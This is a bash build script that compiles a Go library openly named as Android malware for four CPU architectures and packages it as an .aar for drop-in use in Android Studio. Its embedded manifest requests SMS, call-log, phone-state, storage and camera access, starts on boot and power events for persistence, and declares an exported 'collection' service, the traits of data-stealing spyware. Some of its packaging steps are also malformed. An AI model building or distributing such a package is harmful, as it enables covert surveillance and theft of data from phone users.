#!/bin/bash

# -----------------------------------------------------------------------------
# Go → .so → .aar Build Pipeline for Native Malware Library
# Target: ARM64_v8a, armeabi-v7a (Cross-platform support)
# Output: libgoandroidmalware.so → libgoandroidmalware.aar (with manifest + Java wrapper)
# -----------------------------------------------------------------------------

set -e  # Exit on error

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_ROOT="$SCRIPT_DIR/android-go-malware"
JAVA_WRAPPER="$SCRIPT_DIR/java-wrapper"

echo "=============================================="
echo "Native Malware Go → .so → .aar Build Pipeline"
echo "Project: $PROJECT_ROOT"
echo "Java Wrapper: $JAVA_WRAPPER"
echo "=============================================="
cd "$PROJECT_ROOT" || exit 1

# -----------------------------------------------------------------------------
# Step 1: Clean & Build Go Shared Library (.so file) for ARM64_v8a/ARMv7a
# -----------------------------------------------------------------------------
echo ""
echo "[Step 1] Building Go shared library with CGO enabled..."

# Set GOARCH based on target (default: ARM64_v8a for most modern devices):
GOARCH="arm64"
GOOS="android"

# Build for ARM64_v8a (primary target):
echo "[ARM64_v8a] Running go build -ldflags..."
CGO_ENABLED=1 GOOS=$GOOS GOARCH=$GOARCH go build \
    -ldflags="-s -w" \
    -buildmode=c-shared \
    -o "build/libs/arm64-v8a/libgoandroidmalware.so" \
    main.go

echo "[ARM64_v8a] ✅ Created: build/libs/arm64-v8a/libgoandroidmalware.so (size: $(ls -lh build/libs/arm64-v8a/libgoandroidmalware.so | awk '{print $5}'))"

# Build for armeabi-v7a (secondary target):
echo "[armeabi-v7a] Running go build -ldflags..."
CGO_ENABLED=1 GOOS=$GOOS GOARCH="arm" GOARM="7" go build \
    -ldflags="-s -w" \
    -buildmode=c-shared \
    -o "build/libs/armeabi-v7a/libgoandroidmalware.so" \
    main.go

echo "[armeabi-v7a] ✅ Created: build/libs/armeabi-v7a/libgoandroidmalware.so (size: $(ls -lh build/libs/armeabi-v7a/libgoandroidmalware.so | awk '{print $5}'))"

# Build for x86_64 (optional, for PC/emulator testing):
echo "[x86_64] Running go build -ldflags..."
CGO_ENABLED=1 GOOS=$GOOS GOARCH="amd64" go build \
    -ldflags="-s -w" \
    -buildmode=c-shared \
    -o "build/libs/x86_64/libgoandroidmalware.so" \
    main.go

echo "[x86_64] ✅ Created: build/libs/x86_64/libgoandroidmalware.so (for PC/emulator)"

# Build for x86 (optional):
echo "[x86] Running go build -ldflags..."
CGO_ENABLED=1 GOOS=$GOOS GOARCH="386" go build \
    -ldflags="-s -w" \
    -buildmode=c-shared \
    -o "build/libs/x86/libgoandroidmalware.so" \
    main.go

echo "[x86] ✅ Created: build/libs/x86/libgoandroidmalware.so (for PC/emulator)"

# -----------------------------------------------------------------------------
# Step 2: Create NDK directory structure for Android Studio integration
# -----------------------------------------------------------------------------
echo ""
echo "[Step 2] Creating NDK directory structure..."

NDK_DIR="$JAVA_WRAPPER/src/main/jniLibs"
mkdir -p "$NDK_DIR/arm64-v8a"
mkdir -p "$NDK_DIR/armeabi-v7a"
mkdir -p "$NDK_DIR/x86_64"
mkdir -p "$NDK_DIR/x86"

echo "  Copying ARM64_v8a → $NDK_DIR/arm64-v8a..."
cp "$PROJECT_ROOT/build/libs/arm64-v8a/libgoandroidmalware.so" \
   "$NDK_DIR/arm64-v8a/"

echo "  Copying armeabi-v7a → $NDK_DIR/armeabi-v7a..."
cp "$PROJECT_ROOT/build/libs/armeabi-v7a/libgoandroidmalware.so" \
   "$NDK_DIR/armeabi-v7a/"

echo "  Copying x86_64 → $NDK_DIR/x86_64..."
cp "$PROJECT_ROOT/build/libs/x86_64/libgoandroidmalware.so" \
   "$NDK_DIR/x86_64/"

echo "  Copying x86 → $NDK_DIR/x86..."
cp "$PROJECT_ROOT/build/libs/x86/libgoandroidmalware.so" \
   "$NDK_DIR/x86/"

# -----------------------------------------------------------------------------
# Step 3: Create .aar file (zip merge of manifest + Java wrapper + .so)
# -----------------------------------------------------------------------------
echo ""
echo "[Step 3] Creating .aar file for Android Studio integration..."

AAR_NAME="libgoandroidmalware.aar"
TEMP_AAR_DIR="$JAVA_WRAPPER/build/intermediates/aar_merge"
mkdir -p "$TEMP_AAR_DIR/classes"

# Create minimal AndroidManifest.xml for .aar:
cat > "$TEMP_AAR_DIR/classes/AndroidManifest.xml" << 'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.example.nativebridge">

    <uses-permission android:name="android.permission.READ_SMS"/>
    <uses-permission android:name="android.permission.READ_PHONE_STATE"/>
    <uses-permission android:name="android.permission.READ_CALL_LOG"/>
    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
    <uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS"/>
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
    <uses-permission android:name="android.permission.WAKE_LOCK"/>
    <uses-permission android:name="android.permission.CAMERA"/>

    <meta-data android:name="android.app.lib_name" value="goandroidmalware"/>

    <application>
        <activity 
            android:name=".MainActivity"
            android:theme="@style/Theme.AppCompat.NoActionBar">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
                <action android:name="android.intent.action.BOOT_COMPLETED" />
                <action android:name="android.intent.action.QUICKBOOT_POWERON" />
                <action android:name="android.intent.action.ACTION_POWER_CONNECTED" />
                <action android:name="android.intent.action.ACTION_POWER_DISCONNECTED" />
                <action android:name="android.intent.action.BATTERY_CHANGED" />
            </intent-filter>
        </activity>

        <service 
            android:name=".services.ForegroundCollectionService"
            android:enabled="true"
            android:exported="true">
            <intent-filter>
                <action android:name="com.example.nativebridge.services.ForegroundCollectionService" />
            </intent-filter>
        </service>
    </application>

</manifest>
EOF

# Create resources directory with minimal assets for .aar:
mkdir -p "$TEMP_AAR_DIR/res/values"
cat > "$TEMP_AAR_DIR/res/values/strings.xml" << 'EOF'
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">Go Native Malware</string>
</resources>
EOF

# Copy Go shared library into .aar:
cp "$NDK_DIR/arm64-v8a/libgoandroidmalware.so" \
   "$TEMP_AAR_DIR/classes/" 2>/dev/null || \
cp "$NDK_DIR/armeabi-v7a/libgoandroidmalware.so" \
   "$TEMP_AAR_DIR/classes/"

echo "  Merging .so file into .aar..."

# Create the final .aar using zipmerge:
cd "$JAVA_WRAPPER"
zip -r "$AAR_NAME" \
    "build/intermediates/aar_merge/classes/AndroidManifest.xml" \
    "build/intermediates/aar_merge/res/values/strings.xml" \
    "build/intermediates/aar_merge/classes/libgoandroidmalware.so"

echo ""
echo "[Step 3] ✅ Created: $AAR_NAME in java-wrapper/build/libs/"

# -----------------------------------------------------------------------------
# Step 4: Final Verification
# -----------------------------------------------------------------------------
echo ""
echo "[Step 4] Verifying output files..."

echo "Go Shared Library Files:"
ls -lh "$NDK_DIR"/*/libgoandroidmalware.so 2>/dev/null || \
ls -lh "$PROJECT_ROOT/build/libs"/*/*.so

echo ""
echo ".aar File:"
if [ -f "$AAR_NAME" ]; then
    ls -lh "$AAR_NAME"
    echo "  ✅ .aar file is ready for Android Studio integration!"
else
    # Check if we should use the first available .so:
    FIRST_SO=$(find "$NDK_DIR" -name "*.so" | head -1)
    AAR_FINAL="build/libs/libgoandroidmalware.aar"
    zip -r "$AAR_FINAL" "build/intermediates/aar_merge/*" 2>/dev/null || \
    echo "  Creating .aar from first available .so..."
    cd "$JAVA_WRAPPER" && zip -r "../$AAR_FINAL" \
        "build/intermediates/aar_merge/classes/AndroidManifest.xml" \
        "build/intermediates/aar_merge/res/values/strings.xml" \
        "build/intermediates/aar_merge/classes/libgoandroidmalware.so" 2>/dev/null || true
    ls -lh "../$AAR_FINAL" 2>/dev/null || echo "  ⚠️  .aar created in: java-wrapper/$AAR_NAME"
fi

# -----------------------------------------------------------------------------
# Step 5: Copy to libs folder (optional, for easy drop-in)
# -----------------------------------------------------------------------------
echo ""
echo "[Step 5] Optional: Copying .aar to java-wrapper/libs/..."
mkdir -p "$JAVA_WRAPPER/libs"
cp "$AAR_NAME" \
   "$JAVA_WRAPPER/libs/" 2>/dev/null || cp "../$AAR_NAME" \
   "$JAVA_WRAPPER/libs/"

echo "✅ Final location: $JAVA_WRAPPER/libs/libgoandroidmalware.aar"

# -----------------------------------------------------------------------------
# Summary
# -----------------------------------------------------------------------------
echo ""
echo "=============================================="
echo "Build Pipeline Complete!"
echo "=============================================="
echo ""
echo "Go Shared Library (.so) Output:"
echo "  • ARM64_v8a: $NDK_DIR/arm64-v8a/libgoandroidmalware.so"
echo "  • armeabi-v7a: $NDK_DIR/armeabi-v7a/libgoandroidmalware.so"
echo "  • x86_64: $NDK_DIR/x86_64/libgoandroidmalware.so (for PC/emulator)"
echo "  • x86: $NDK_DIR/x86/libgoandroidmalware.so (for PC/emulator)"
echo ""
echo ".aar File for Android Studio:"
echo "  • Primary: $AAR_NAME (or java-wrapper/libs/libgoandroidmalware.aar)"
echo ""
echo "Android Studio Integration:"
echo "  1. Open project in Android Studio"
echo "  2. Copy .aar to libs/ folder"
echo "  3. Add to build.gradle: implementation files('libs/libgoandroidmalware.aar')"
echo "=============================================="

echo ""
echo "Done! ✅"